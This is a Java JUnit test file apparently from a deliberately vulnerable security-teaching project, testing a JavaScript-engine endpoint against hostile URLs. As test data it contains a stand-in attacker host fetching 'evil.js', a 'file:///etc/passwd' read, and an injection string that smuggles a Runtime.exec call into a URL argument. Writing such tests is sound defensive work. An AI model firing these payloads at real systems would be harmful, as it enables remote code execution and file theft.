package org.joychou.controller;

import org.joychou.config.SafeDomainParser;
import org.joychou.security.SecurityUtil;
import org.junit.Assert;
import org.junit.BeforeClass;
import org.junit.Test;

public class RceTest {

    private static final Rce rce = new Rce();

    @BeforeClass
    public static void setup() {
        new SafeDomainParser();
    }

    @Test
    public void testJsEngineNullUrl() throws Exception {
        rce.jsEngine(null);
    }

    @Test
    public void testJsEngineUntrustedUrl() throws Exception {
        rce.jsEngine("http://attacker.com/evil.js");
        Assert.assertNull(SecurityUtil.checkURL("http://attacker.com/evil.js"));
    }

    @Test
    public void testJsEngineInvalidScheme() throws Exception {
        rce.jsEngine("file:///etc/passwd");
        Assert.assertNull(SecurityUtil.checkURL("file:///etc/passwd"));
    }

    @Test
    public void testJsEngineBlockedDomain() throws Exception {
        rce.jsEngine("http://evil.joychou.org/evil.js");
        Assert.assertNull(SecurityUtil.checkURL("http://evil.joychou.org/evil.js"));
    }

    @Test
    public void testJsEngineInjectionUrl() throws Exception {
        String injectionUrl = "http://joychou.org/test.js\"); java.lang.Runtime.getRuntime().exec(\"calc\"); //";
        rce.jsEngine(injectionUrl);
    }

    @Test
    public void testJsEngineSafeUrlValidation() {
        String safeUrl = "http://joychou.org/test.js";
        Assert.assertEquals(safeUrl, SecurityUtil.checkURL(safeUrl));
    }
}
